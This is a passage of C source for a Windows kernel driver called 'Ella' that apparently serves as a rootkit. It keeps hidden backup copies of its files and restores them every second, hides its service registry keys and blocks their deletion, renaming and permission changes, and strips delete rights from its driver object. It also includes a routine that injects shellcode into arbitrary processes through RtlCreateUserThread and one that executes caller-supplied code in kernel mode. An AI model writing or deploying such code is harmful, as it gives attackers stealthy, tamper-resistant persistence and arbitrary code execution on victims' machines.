        FILE_OPEN_IF, FILE_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (NT_SUCCESS(st)) ZwClose(h);
    return st;
}

static BOOLEAN KernelFileExists(PCWSTR P) {
    UNICODE_STRING u; RtlInitUnicodeString(&u, P);
    OBJECT_ATTRIBUTES oa = { sizeof(oa) };
    InitializeObjectAttributes(&oa, &u, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE h = NULL; IO_STATUS_BLOCK iosb = { 0 };
    NTSTATUS st = ZwCreateFile(&h, FILE_READ_ATTRIBUTES | SYNCHRONIZE, &oa, &iosb,
        NULL, FILE_ATTRIBUTE_NORMAL,
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        FILE_OPEN, FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (!NT_SUCCESS(st)) return FALSE;
    FILE_STANDARD_INFORMATION fsi = { 0 };
    st = ZwQueryInformationFile(h, &iosb, &fsi, sizeof(fsi), FileStandardInformation);
    ZwClose(h);
    if (!NT_SUCCESS(st)) return FALSE;
    return fsi.EndOfFile.QuadPart > 0;
}

static NTSTATUS CopyFileKernel(PCWSTR Src, PCWSTR Dst) {
    UNICODE_STRING su, du;
    RtlInitUnicodeString(&su, Src); RtlInitUnicodeString(&du, Dst);
    OBJECT_ATTRIBUTES soa = { sizeof(soa) }, doa = { sizeof(doa) };
    InitializeObjectAttributes(&soa, &su, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    InitializeObjectAttributes(&doa, &du, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    HANDLE hs = NULL, hd = NULL; IO_STATUS_BLOCK iosb = { 0 };
    NTSTATUS st = ZwCreateFile(&hs, FILE_READ_DATA | SYNCHRONIZE, &soa, &iosb,
        NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ | FILE_SHARE_DELETE,
        FILE_OPEN, FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (!NT_SUCCESS(st)) return st;
    st = ZwCreateFile(&hd, FILE_WRITE_DATA | SYNCHRONIZE, &doa, &iosb,
        NULL, FILE_ATTRIBUTE_NORMAL, 0, FILE_OVERWRITE_IF,
        FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);
    if (!NT_SUCCESS(st)) { ZwClose(hs); return st; }

    PVOID buf = ExAllocatePoolWithTag(NonPagedPool, 0x10000, 'cvRr');
    if (!buf) { ZwClose(hs); ZwClose(hd); return STATUS_INSUFFICIENT_RESOURCES; }

    LARGE_INTEGER readOff = { 0 };
    for (;;) {
        st = ZwReadFile(hs, NULL, NULL, NULL, &iosb, buf, 0x10000, &readOff, NULL);
        if (st == STATUS_END_OF_FILE) { st = STATUS_SUCCESS; break; }
        if (!NT_SUCCESS(st)) break;
        ULONG n = (ULONG)iosb.Information;
        if (n == 0) { st = STATUS_SUCCESS; break; }
        st = ZwWriteFile(hd, NULL, NULL, NULL, &iosb, buf, n, NULL, NULL);
        if (!NT_SUCCESS(st)) break;
        readOff.QuadPart += n;
    }
    ExFreePoolWithTag(buf, 'cvRr');
    ZwClose(hs); ZwClose(hd);
    return st;
}

static BOOLEAN RestoreIfMissing(PCWSTR Live, PCWSTR B32, PCWSTR B64, PCWSTR Tag) {
    if (KernelFileExists(Live)) return TRUE;
    if (KernelFileExists(B32)) {
        NTSTATUS st = CopyFileKernel(B32, Live);
        ELLA_LOG("[Ella] Restore %ws: from B32 -> 0x%08X\n", Tag, st);
        if (NT_SUCCESS(st)) return TRUE;
    }
    if (KernelFileExists(B64)) {
        NTSTATUS st = CopyFileKernel(B64, Live);
        ELLA_LOG("[Ella] Restore %ws: from B64 -> 0x%08X\n", Tag, st);
        if (NT_SUCCESS(st)) return TRUE;
    }
    ELLA_LOG("[Ella] Restore %ws: no backup available\n", Tag);
    return FALSE;
}

static VOID SeedOne(PCWSTR Live, PCWSTR Backup, PCWSTR Tag) {
    if (KernelFileExists(Backup)) return;
    if (!KernelFileExists(Live)) return;
    NTSTATUS st = CopyFileKernel(Live, Backup);
    ELLA_LOG("[Ella] Seed backup %ws -> 0x%08X\n", Tag, st);
}

static VOID SeedBackupsIfMissing(VOID) {
    EnsureDirKernel(L"\\SystemRoot\\System32\\win32");
    EnsureDirKernel(L"\\SystemRoot\\System32\\win64");
    SeedOne(g_LiveSysPath, g_BackupSys32, L"sys32");
    SeedOne(g_LiveSysPath, g_BackupSys64, L"sys64");
    SeedOne(g_LiveExePath, g_BackupExe32, L"exe32");
    SeedOne(g_LiveExePath, g_BackupExe64, L"exe64");
}

static VOID SelfRecoverFiles(VOID) {
    RestoreIfMissing(g_LiveSysPath, g_BackupSys32, g_BackupSys64, L"Ella.sys");
    RestoreIfMissing(g_LiveExePath, g_BackupExe32, g_BackupExe64, L"PopKernEL.exe");
}

static VOID ReHardenWorker(PVOID Ctx) {
    UNREFERENCED_PARAMETER(Ctx);

    /* Settle, then create dirs and seed backups once. */
    SafeDelaySeconds(5);
    BeginInternalFileOp();
    SeedBackupsIfMissing();
    EndInternalFileOp();

    /* 1-second poll. Completely independent of the minifilter. */
    LARGE_INTEGER iv; iv.QuadPart = -1 * 1000 * 1000LL;
    while (1) {
        NTSTATUS w = KeWaitForSingleObject(&g_ReElevateStop, Executive, KernelMode, FALSE, &iv);
        if (w == STATUS_SUCCESS) break;
        if (g_ProtectionDisabled) continue;
        BeginInternalFileOp();
        SelfRecoverFiles();
        EndInternalFileOp();
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

/* ================================================================== */
/* Registry protection: hide Ella's service key from non-trusted     */
/* callers, and block all access to it.                               */
/* ================================================================== */

/* Canonical list. Every entry is "protected key + everything under it".
   Parents for enumeration filtering are derived, not duplicated. */
typedef struct _PROT_REG_ENTRY {
    UNICODE_STRING Path;       /* e.g. \Registry\Machine\SYSTEM\...\Services\Ella */
    BOOLEAN        HideOnly;   /* TRUE = block writes + hide; FALSE = full block */
} PROT_REG_ENTRY;

static PROT_REG_ENTRY g_ProtectedReg[] = {
    { RTL_CONSTANT_STRING(L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\Ella"), FALSE },
    { RTL_CONSTANT_STRING(L"\\Registry\\Machine\\SYSTEM\\ControlSet001\\Services\\Ella"), FALSE },
    { RTL_CONSTANT_STRING(L"\\Registry\\Machine\\SYSTEM\\ControlSet002\\Services\\Ella"), FALSE },
};

static OB_PREOP_CALLBACK_STATUS EllaDrvPreCallback(
    PVOID Ctx, POB_PRE_OPERATION_INFORMATION Info)
{
    UNREFERENCED_PARAMETER(Ctx);
    if (Info->ObjectType != *IoDriverObjectType) return OB_PREOP_SUCCESS;
    PDRIVER_OBJECT drv = (PDRIVER_OBJECT)Info->Object;
    /* Only our own driver object. */
    if (drv != g_DeviceObject->DriverObject) return OB_PREOP_SUCCESS;
    if (Info->KernelHandle) return OB_PREOP_SUCCESS;
    if (g_ProtectionDisabled) return OB_PREOP_SUCCESS;

    if (Info->Operation == OB_OPERATION_HANDLE_CREATE) {
        Info->Parameters->CreateHandleInformation.DesiredAccess &= ~DELETE;
        Info->Parameters->CreateHandleInformation.DesiredAccess &= ~WRITE_DAC;
    }
    else if (Info->Operation == OB_OPERATION_HANDLE_DUPLICATE) {
        Info->Parameters->DuplicateHandleInformation.DesiredAccess &= ~DELETE;
        Info->Parameters->DuplicateHandleInformation.DesiredAccess &= ~WRITE_DAC;
    }
    return OB_PREOP_SUCCESS;
}

static NTSTATUS EllaProtectDriverObject(VOID) {
    OB_CALLBACK_REGISTRATION reg = { 0 };
    OB_OPERATION_REGISTRATION op = { 0 };
    UNICODE_STRING altitude;
    RtlInitUnicodeString(&altitude, L"385201");

    op.ObjectType = IoDriverObjectType;
    op.Operations = OB_OPERATION_HANDLE_CREATE | OB_OPERATION_HANDLE_DUPLICATE;
    op.PreOperation = EllaDrvPreCallback;

    reg.Version = OB_FLT_REGISTRATION_VERSION;
    reg.OperationRegistrationCount = 1;
    reg.Altitude = altitude;
    reg.RegistrationContext = NULL;
    reg.OperationRegistration = &op;

    NTSTATUS st = ObRegisterCallbacks(&reg, &g_DrvObHandle);
    if (NT_SUCCESS(st)) ELLA_LOG("[Ella] Driver object protected\n");
    else                ELLA_LOG("[Ella] ObRegisterCallbacks(drv) failed: 0x%08X\n", st);
    return st;
}

static VOID EllaUnprotectDriverObject(VOID) {
    if (g_DrvObHandle) {
        ObUnRegisterCallbacks(g_DrvObHandle);
        g_DrvObHandle = NULL;
    }
}
/* ------------------------------------------------------------------ */
/* Name helpers                                                        */
/* ------------------------------------------------------------------ */

/* Case-insensitive equality, length-bounded, no allocation. */
static BOOLEAN RegNameEqualCI(PCUNICODE_STRING A, PCUNICODE_STRING B) {
    if (!A || !B || A->Length != B->Length || !A->Buffer || !B->Buffer) return FALSE;
    for (ULONG i = 0; i < A->Length / sizeof(WCHAR); i++) {
        WCHAR a = A->Buffer[i], b = B->Buffer[i];
        if (a >= L'A' && a <= L'Z') a = (WCHAR)(a + 32);
        if (b >= L'A' && b <= L'Z') b = (WCHAR)(b + 32);
        if (a != b) return FALSE;
    }
    return TRUE;
}

/* TRUE if Full starts with Prefix (component-aware: next char must be \ or end). */
static BOOLEAN RegNameHasPrefix(PCUNICODE_STRING Full, PCUNICODE_STRING Prefix) {
    if (!Full || !Prefix || !Full->Buffer || !Prefix->Buffer) return FALSE;
    if (Full->Length < Prefix->Length) return FALSE;
    UNICODE_STRING t;
    t.Buffer = Full->Buffer;
    t.Length = Prefix->Length;
    t.MaximumLength = Prefix->Length;
    if (!RegNameEqualCI(&t, Prefix)) return FALSE;
    if (Full->Length == Prefix->Length) return TRUE;
    return Full->Buffer[Prefix->Length / sizeof(WCHAR)] == L'\\';
}

/* TRUE if key is a protected path or a descendant of one. */
static BOOLEAN RegIsProtectedName(PCUNICODE_STRING Name, PBOOLEAN pHideOnly) {
    for (ULONG i = 0; i < ARRAYSIZE(g_ProtectedReg); i++) {
        if (RegNameHasPrefix(Name, &g_ProtectedReg[i].Path)) {
            if (pHideOnly) *pHideOnly = g_ProtectedReg[i].HideOnly;
            return TRUE;
        }
    }
    return FALSE;
}

/* TRUE if key is the parent of any protected entry (i.e. enumeration of this
   key would reveal a protected child). */
static BOOLEAN RegIsParentOfProtectedName(PCUNICODE_STRING Name) {
    for (ULONG i = 0; i < ARRAYSIZE(g_ProtectedReg); i++) {
        PCUNICODE_STRING p = &g_ProtectedReg[i].Path;
        /* Parent length = length of path up to the last backslash. */
        ULONG parentLen = 0;
        for (ULONG k = 0; k < p->Length / sizeof(WCHAR); k++) {
            if (p->Buffer[k] == L'\\') parentLen = (k + 1) * sizeof(WCHAR);
        }
        if (parentLen == 0) continue;
        UNICODE_STRING parent;
        parent.Buffer = p->Buffer;
        parent.Length = parentLen - sizeof(WCHAR); /* drop trailing backslash */
        parent.MaximumLength = parent.Length;
        UNICODE_STRING q;
        q.Buffer = Name->Buffer;
        q.Length = Name->Length;
        q.MaximumLength = Name->Length;
        if (RegNameEqualCI(&q, &parent)) return TRUE;
    }
    return FALSE;
}

/* Resolve a registry object to its full name. Caller must
   CmCallbackReleaseKeyObjectIDEx when this returns TRUE. */
static BOOLEAN RegGetObjectName(PVOID KeyObject, PUNICODE_STRING* ppName) {
    if (!KeyObject || !g_RegCookie.QuadPart) return FALSE;
    UNICODE_STRING* name = NULL;
    NTSTATUS st = CmCallbackGetKeyObjectIDEx(&g_RegCookie, KeyObject,
        NULL, &name, 0);
    if (!NT_SUCCESS(st) || !name) return FALSE;
    *ppName = name;
    return TRUE;
}

/* TRUE if the last component of Name equals Component (used for enum filtering). */
static BOOLEAN RegNameLastComponentEquals(PCUNICODE_STRING Name, PCUNICODE_STRING Component) {
    if (!Name || !Component || !Name->Buffer || !Component->Buffer) return FALSE;
    if (Name->Length < Component->Length) return FALSE;
    UNICODE_STRING t;
    t.Buffer = (PWCH)((PUCHAR)Name->Buffer + Name->Length - Component->Length);
    t.Length = Component->Length;
    t.MaximumLength = Component->Length;
    if (!RegNameEqualCI(&t, Component)) return FALSE;
    /* must be preceded by \ or be the whole name */
    if (Name->Length == Component->Length) return TRUE;
    ULONG idx = (Name->Length - Component->Length) / sizeof(WCHAR) - 1;
    return Name->Buffer[idx] == L'\\';
}

/* Return TRUE if a child entry named ChildName under ParentKeyName is protected
   and should be filtered from enumeration. */
static BOOLEAN RegEnumChildIsProtected(PCUNICODE_STRING ParentName, PCUNICODE_STRING ChildName) {
    if (!ParentName || !ChildName || !ChildName->Buffer) return FALSE;
    UNICODE_STRING parent = *ParentName;
    /* Build "\Parent\Child" length check without allocating: just compare
       the child name against the last component of each protected entry,
       and require the parent to equal that entry's parent. */
    for (ULONG i = 0; i < ARRAYSIZE(g_ProtectedReg); i++) {
        PCUNICODE_STRING p = &g_ProtectedReg[i].Path;
        ULONG parentLen = 0;
        for (ULONG k = 0; k < p->Length / sizeof(WCHAR); k++)
            if (p->Buffer[k] == L'\\') parentLen = (k + 1) * sizeof(WCHAR);
        if (parentLen == 0) continue;

        UNICODE_STRING entryParent;
        entryParent.Buffer = p->Buffer;
        entryParent.Length = parentLen - sizeof(WCHAR);
        entryParent.MaximumLength = entryParent.Length;
        if (!RegNameEqualCI(&parent, &entryParent)) continue;

        UNICODE_STRING last;
        last.Buffer = (PWCH)((PUCHAR)p->Buffer + parentLen);
        last.Length = p->Length - parentLen;
        last.MaximumLength = last.Length;
        if (RegNameEqualCI(ChildName, &last)) return TRUE;
    }
    return FALSE;
}

/* ------------------------------------------------------------------ */
/* Reg callback                                                        */
/* ------------------------------------------------------------------ */
#ifndef ELLA_DISABLE_REG_PROTECTION

static NTSTATUS EllaRegCallback(PVOID Ctx, PVOID Arg1, PVOID Arg2) {
    UNREFERENCED_PARAMETER(Ctx);
    REG_NOTIFY_CLASS cls = (REG_NOTIFY_CLASS)(ULONG_PTR)Arg1;
    if (g_ProtectionDisabled) return STATUS_SUCCESS;
    if (IsInternalRegOp())    return STATUS_SUCCESS;

    PVOID keyObj = NULL;
    UNICODE_STRING* name = NULL;
    BOOLEAN hideOnly = FALSE;

    switch (cls) {
    case RegNtPreDeleteKey: {
        PREG_DELETE_KEY_INFORMATION info = (PREG_DELETE_KEY_INFORMATION)Arg2;
        if (!info) break;
        UNICODE_STRING* pname = NULL;
        if (RegGetObjectName(info->Object, &pname)) {
            BOOLEAN hide = FALSE;
            BOOLEAN prot = RegIsProtectedName(pname, &hide);
            ELLA_LOG("[Ella] DelKey: path=%wZ prot=%d trusted=%d internal=%d prevMode=%d pid=%lu\n",
                pname, prot, CallerIsTrusted(), IsInternalRegOp(),
                (int)ExGetPreviousMode(), (ULONG)(ULONG_PTR)PsGetCurrentProcessId());
            CmCallbackReleaseKeyObjectIDEx(pname);
        }
        keyObj = info->Object;
        break;
    }
    case RegNtPreSetValueKey: {
        PREG_SET_VALUE_KEY_INFORMATION info = (PREG_SET_VALUE_KEY_INFORMATION)Arg2;
        if (!info) break;
        keyObj = info->Object;
        break;
    }
    case RegNtPreDeleteValueKey: {
        PREG_DELETE_VALUE_KEY_INFORMATION info = (PREG_DELETE_VALUE_KEY_INFORMATION)Arg2;
        if (!info) break;
        keyObj = info->Object;
        break;
    }
    case RegNtPreCreateKeyEx: {
        PREG_CREATE_KEY_INFORMATION info = (PREG_CREATE_KEY_INFORMATION)Arg2;
        if (!info || !info->CompleteName) break;
        if (RegIsProtectedName(info->CompleteName, &hideOnly)) {
            if (!CallerIsTrusted() || hideOnly) {
                ELLA_LOG("[Ella] Reg: BLOCKED create-key on %wZ\n", info->CompleteName);
                return STATUS_ACCESS_DENIED;
            }
        }
        return STATUS_SUCCESS;
    }
    case RegNtPreOpenKeyEx: {
        PREG_OPEN_KEY_INFORMATION info = (PREG_OPEN_KEY_INFORMATION)Arg2;
        if (!info || !info->CompleteName) break;
        if (RegIsProtectedName(info->CompleteName, &hideOnly)) {
            if (!CallerIsTrusted() || hideOnly) {
                ELLA_LOG("[Ella] Reg: BLOCKED open-key on %wZ\n", info->CompleteName);
                return STATUS_ACCESS_DENIED;
            }
        }
        return STATUS_SUCCESS;
    }
    case RegNtPreQueryValueKey: {
        PREG_QUERY_VALUE_KEY_INFORMATION info = (PREG_QUERY_VALUE_KEY_INFORMATION)Arg2;
        if (!info) break;
        keyObj = info->Object;
        break;
    }
    case RegNtPreEnumerateKey: {
        PREG_ENUMERATE_KEY_INFORMATION info = (PREG_ENUMERATE_KEY_INFORMATION)Arg2;
        if (!info || !info->KeyInformation) break;
        /* NOTE: still uses the Pre callback's uninitialized output buffer.
           See the "still broken" note at the bottom. */
        UNICODE_STRING* pname = NULL;
        if (!RegGetObjectName(info->Object, &pname)) return STATUS_SUCCESS;
        BOOLEAN isParent = RegIsParentOfProtectedName(pname);
        UNICODE_STRING child;
        child.Buffer = info->KeyInformation;
        child.Length = (USHORT)info->Length;
        child.MaximumLength = child.Length;
        BOOLEAN hidden = isParent && RegEnumChildIsProtected(pname, &child);
        CmCallbackReleaseKeyObjectIDEx(pname);
        if (hidden && !CallerIsTrusted()) {
            return STATUS_NO_MORE_ENTRIES;
        }
        return STATUS_SUCCESS;
    }
    case RegNtPreEnumerateValueKey: {
        PREG_ENUMERATE_VALUE_KEY_INFORMATION info = (PREG_ENUMERATE_VALUE_KEY_INFORMATION)Arg2;
        if (!info) break;
        UNICODE_STRING* pname = NULL;
        if (!RegGetObjectName(info->Object, &pname)) return STATUS_SUCCESS;
        BOOLEAN prot = RegIsProtectedName(pname, &hideOnly);
        CmCallbackReleaseKeyObjectIDEx(pname);
        if (prot && (!CallerIsTrusted() || hideOnly)) {
            return STATUS_NO_MORE_ENTRIES;
        }
        return STATUS_SUCCESS;
    }
                                  /* FIX #5: block ACL changes on protected keys (or their ancestors)
                                     by non-trusted callers. Stops "grant yourself DELETE, then delete". */
    case RegNtPreSetKeySecurity: {
        PREG_SET_KEY_SECURITY_INFORMATION info = (PREG_SET_KEY_SECURITY_INFORMATION)Arg2;
        if (!info) break;
        keyObj = info->Object;
        break;
    }
                               /* FIX #6: block renames of protected keys (or their ancestors).
                                  Moving the subtree out of the way is functionally a delete. */
    case RegNtPreRenameKey: {
        PREG_RENAME_KEY_INFORMATION info = (PREG_RENAME_KEY_INFORMATION)Arg2;
        if (!info) break;
        keyObj = info->Object;
        break;
    }
    default:
        return STATUS_SUCCESS;
    }

    if (!keyObj) return STATUS_SUCCESS;
    if (!RegGetObjectName(keyObj, &name)) return STATUS_SUCCESS;

    BOOLEAN prot = RegIsProtectedName(name, &hideOnly);

    /* Delete / rename / re-ACL of an ANCESTOR affects the protected
       subtree (e.g. HKLM\SOFTWARE\Vendor contains Vendor\Ella). */
    if ((cls == RegNtPreDeleteKey ||
        cls == RegNtPreRenameKey ||
        cls == RegNtPreSetKeySecurity) && !prot) {
        prot = RegIsParentOfProtectedName(name);
    }

    if (prot && (!CallerIsTrusted() || hideOnly)) {
        ELLA_LOG("[Ella] Reg: BLOCKED op (cls=%d) on %wZ\n", (int)cls, name);
        CmCallbackReleaseKeyObjectIDEx(name);
        return STATUS_ACCESS_DENIED;
    }
    CmCallbackReleaseKeyObjectIDEx(name);
    return STATUS_SUCCESS;
}

/* FIX (earlier): takes PDRIVER_OBJECT, not g_DeviceObject. */
static NTSTATUS EllaRegisterRegCallback(PDRIVER_OBJECT DriverObject) {
    if (g_RegCallbackRegistered) return STATUS_SUCCESS;
    if (!DriverObject) return STATUS_INVALID_PARAMETER;

    UNICODE_STRING altitude;
    RtlInitUnicodeString(&altitude, L"380000");

    NTSTATUS st = CmRegisterCallbackEx(EllaRegCallback, &altitude, DriverObject,
        NULL, &g_RegCookie, NULL);

    if (NT_SUCCESS(st)) {
        g_RegCallbackRegistered = TRUE;
        ELLA_LOG("[Ella] Registry callback registered (altitude %wZ)\n", &altitude);
    }
    else {
        ELLA_LOG("[Ella] CmRegisterCallbackEx failed: 0x%08X (altitude %wZ)\n",
            st, &altitude);
    }
    return st;
}

static VOID EllaUnregisterRegCallback(VOID) {
    if (g_RegCallbackRegistered) {
        CmUnRegisterCallback(g_RegCookie);
        g_RegCallbackRegistered = FALSE;
        g_RegCookie.QuadPart = 0;
    }
}

#else
/* FIX: keep the stub signature in sync. */
static NTSTATUS EllaRegisterRegCallback(PDRIVER_OBJECT DriverObject) {
    UNREFERENCED_PARAMETER(DriverObject);
    return STATUS_SUCCESS;
}
static VOID EllaUnregisterRegCallback(VOID) {}
#endif


static ULONG_PTR g_NtSize = 0;
static ULONG_PTR GetPteBase(VOID);
/* ------------------------------------------------------------------ */
/* Module-list types (self-contained; winternl.h not usable in km)    */
/* ------------------------------------------------------------------ */
typedef struct _RTL_PROCESS_MODULE_INFORMATION {
    HANDLE Section;
    PVOID  MappedBase;
    PVOID  ImageBase;
    ULONG  ImageSize;
    ULONG  Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR  FullPathName[256];
} RTL_PROCESS_MODULE_INFORMATION, * PRTL_PROCESS_MODULE_INFORMATION;

typedef struct _RTL_PROCESS_MODULES {
    ULONG NumberOfModules;
    RTL_PROCESS_MODULE_INFORMATION Modules[1];
} RTL_PROCESS_MODULES, * PRTL_PROCESS_MODULES;

static ULONG_PTR GetNtKernelBase(VOID)
{
    ULONG_PTR base = 0;
    ULONG needed = 0;
    PRTL_PROCESS_MODULES mods;
    NTSTATUS st;

    st = ZwQuerySystemInformation(11, NULL, 0, &needed);
    if (needed == 0)
        return 0;

    mods = (PRTL_PROCESS_MODULES)
        ExAllocatePoolWithTag(NonPagedPool, needed, 'llAE');
    if (!mods)
        return 0;

    st = ZwQuerySystemInformation(11, mods, needed, &needed);
    if (NT_SUCCESS(st) && mods->NumberOfModules > 0) {
        base = (ULONG_PTR)mods->Modules[0].ImageBase;
        g_NtSize = mods->Modules[0].ImageSize;
        DbgPrint("[Ella] ntoskrnl base = 0x%llX (size 0x%X)\n",
            (UINT64)base, g_NtSize);
    }

    ExFreePoolWithTag(mods, 'llAE');
    return base;
}

static ULONG_PTR GetPteBase(VOID) {
    if (g_PteBase) return g_PteBase;

    /* Source 1: MiGetPteAddress — mov rax, imm64 (48 B8) */
    UNICODE_STRING n1 = RTL_CONSTANT_STRING(L"MiGetPteAddress");
    PUCHAR fn = (PUCHAR)MmGetSystemRoutineAddress(&n1);
    if (fn) {
        __try {
            for (int i = 0; i < 0x40 - 10; i++) {
                if (fn[i] == 0x48 && fn[i + 1] == 0xB8) {
                    ULONG_PTR imm = *(ULONG_PTR*)(fn + i + 2);
                    if ((imm >> 48) == 0xFFFF && (imm & 0x1FF) == 0) {
                        g_PteBase = imm;
                        DbgPrint("[Ella] PTE base = 0x%llX (MiGetPteAddress+0x%X)\n",
                            (UINT64)imm, i);
                        return imm;
                    }
                }
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {}
    }

    /* Source 2: MmGetVirtualForPhysical — mov rdx, imm64 (48 BA) */
    UNICODE_STRING n2 = RTL_CONSTANT_STRING(L"MmGetVirtualForPhysical");
    PUCHAR fn2 = (PUCHAR)MmGetSystemRoutineAddress(&n2);
    if (fn2) {
        __try {
            for (int i = 0; i < 0x40 - 10; i++) {
                if (fn2[i] == 0x48 && fn2[i + 1] == 0xBA) {
                    ULONG_PTR imm = *(ULONG_PTR*)(fn2 + i + 2);
                    if ((imm >> 48) == 0xFFFF && (imm & 0x1FF) == 0) {
                        g_PteBase = imm;
                        DbgPrint("[Ella] PTE base = 0x%llX (MmGetVirtualForPhysical+0x%X)\n",
                            (UINT64)imm, i);
                        return imm;
                    }
                }
            }
        }
        __except (EXCEPTION_EXECUTE_HANDLER) {}
    }

    DbgPrint("[Ella] PTE base NOT resolved — PTE writes will use physical path\n");
    return 0;
}


/* ================================================================== */
/* Kernel-mode shellcode injection (two-step: RW -> RX -> thread)      */
/* ================================================================== */

NTSTATUS NTAPI ZwProtectVirtualMemory(
    HANDLE ProcessHandle,
    PVOID* BaseAddress,
    PSIZE_T RegionSize,
    ULONG NewProtect,
    PULONG OldProtect
);

/* RtlCreateUserThread is exported but not declared in WDK headers. */
typedef NTSTATUS(NTAPI* PFN_RtlCreateUserThread)(
    HANDLE ProcessHandle,
    PSECURITY_DESCRIPTOR SecurityDescriptor,
    BOOLEAN CreateSuspended,
    ULONG StackZeroBits,
    SIZE_T StackReserve,
    SIZE_T StackCommit,
    PVOID StartAddress,
    PVOID Parameter,
    PHANDLE ThreadHandle,
    PCLIENT_ID ClientId);

static PFN_RtlCreateUserThread g_pRtlCreateUserThread = NULL;

static PFN_RtlCreateUserThread ResolveRtlCreateUserThread(VOID) {
    if (g_pRtlCreateUserThread) return g_pRtlCreateUserThread;
    UNICODE_STRING name;
    RtlInitUnicodeString(&name, L"RtlCreateUserThread");
    g_pRtlCreateUserThread = (PFN_RtlCreateUserThread)
        MmGetSystemRoutineAddress(&name);
    return g_pRtlCreateUserThread;
}

static NTSTATUS InjectShellcodeKernel(HANDLE Pid, PVOID Code, ULONG CodeLen) {
    if (!Pid || Pid == (HANDLE)4 || Pid == PsGetCurrentProcessId())
        return STATUS_INVALID_PARAMETER;
    if (!Code || CodeLen == 0 || CodeLen > 0x100000)
        return STATUS_INVALID_PARAMETER;

    PFN_RtlCreateUserThread pCreateThread = ResolveRtlCreateUserThread();
    if (!pCreateThread) return STATUS_PROCEDURE_NOT_FOUND;

    PEPROCESS target = NULL;
    NTSTATUS st = PsLookupProcessByProcessId(Pid, &target);
    if (!NT_SUCCESS(st)) return st;

    HANDLE hProc = NULL;
    CLIENT_ID cid = { Pid, NULL };
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(&oa, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
    st = ZwOpenProcess(&hProc, PROCESS_ALL_ACCESS, &oa, &cid);
    if (!NT_SUCCESS(st)) { ObDereferenceObject(target); return st; }

    /* ---- STEP 1: allocate RW (not RWX) --------------------------- */
    PVOID remoteBuf = NULL;
    SIZE_T allocSize = CodeLen;
    st = ZwAllocateVirtualMemory(hProc, &remoteBuf, 0, &allocSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!NT_SUCCESS(st) || !remoteBuf) {
        ZwClose(hProc);
        ObDereferenceObject(target);
        return NT_SUCCESS(st) ? STATUS_UNSUCCESSFUL : st;
    }

    /* ---- STEP 2: write shellcode (attach + copy) ----------------- */
    KAPC_STATE apc;
    KeStackAttachProcess(target, &apc);
    __try {
        RtlCopyMemory(remoteBuf, Code, CodeLen);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        KeUnstackDetachProcess(&apc);
        SIZE_T freeSize = 0;
        ZwFreeVirtualMemory(hProc, &remoteBuf, &freeSize, MEM_RELEASE);
        ZwClose(hProc);
        ObDereferenceObject(target);
        return STATUS_ACCESS_VIOLATION;
    }
    KeUnstackDetachProcess(&apc);

    /* ---- STEP 3: flip RW -> RX ----------------------------------- */
    PVOID protectAddr = remoteBuf;
    SIZE_T protectSize = CodeLen;
    ULONG oldProtect = 0;
    st = ZwProtectVirtualMemory(hProc, &protectAddr, &protectSize,
        PAGE_EXECUTE_READ, &oldProtect);
    if (!NT_SUCCESS(st)) {
        SIZE_T freeSize = 0;
        ZwFreeVirtualMemory(hProc, &remoteBuf, &freeSize, MEM_RELEASE);
        ZwClose(hProc);
        ObDereferenceObject(target);
        return st;
    }

    /* ---- STEP 4: create the remote thread ------------------------ */
    HANDLE hThread = NULL;
    st = pCreateThread(hProc, NULL, FALSE, 0, 0, 0,
        remoteBuf, NULL, &hThread, NULL);
    if (NT_SUCCESS(st) && hThread) {
        ZwClose(hThread);
    }
    else if (!NT_SUCCESS(st)) {
        SIZE_T freeSize = 0;
        ZwFreeVirtualMemory(hProc, &remoteBuf, &freeSize, MEM_RELEASE);
    }

    ZwClose(hProc);
    ObDereferenceObject(target);
    return st;
}
static NTSTATUS KernelExec(PVOID Code, ULONG CodeLen, HANDLE AttachPid) {
    if (KeGetCurrentIrql() != PASSIVE_LEVEL)
        return STATUS_INVALID_DEVICE_STATE;
    if (!Code || CodeLen == 0 || CodeLen > 0x100000)
        return STATUS_INVALID_PARAMETER;

    /* Allocate RWX in the caller's user VA space (valid + executable
       from kernel mode without needing an MDL/PTE hack). */
    PVOID execBuf = NULL;
    SIZE_T allocSize = CodeLen;
    NTSTATUS st = ZwAllocateVirtualMemory(ZwCurrentProcess(), &execBuf, 0,
        &allocSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!NT_SUCCESS(st) || !execBuf) return st;

    __try {
        ProbeForRead(Code, CodeLen, 1);
        RtlCopyMemory(execBuf, Code, CodeLen);
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        SIZE_T freeSize = 0;
        ZwFreeVirtualMemory(ZwCurrentProcess(), &execBuf, &freeSize, MEM_RELEASE);
        return GetExceptionCode();
    }

    /* Attach is only valid if the shellcode needs the target's user VA space.
       execBuf lives in the CALLER's VA space, so after attach it is unmapped.
       For a self-contained Ring-0 payload, DO NOT attach. */
    KAPC_STATE apc;
    BOOLEAN attached = FALSE;
    if (AttachPid && AttachPid != (HANDLE)4 && AttachPid != PsGetCurrentProcessId()) {
        PEPROCESS t = NULL;
        if (NT_SUCCESS(PsLookupProcessByProcessId(AttachPid, &t))) {
            KeStackAttachProcess(t, &apc);   /* VOID on this WDK */
            ObDereferenceObject(t);
            attached = TRUE;
        }

    }

    NTSTATUS callStatus = STATUS_SUCCESS;
    __try {
        typedef NTSTATUS(*kcode_t)(void);
        callStatus = ((kcode_t)execBuf)();
    }
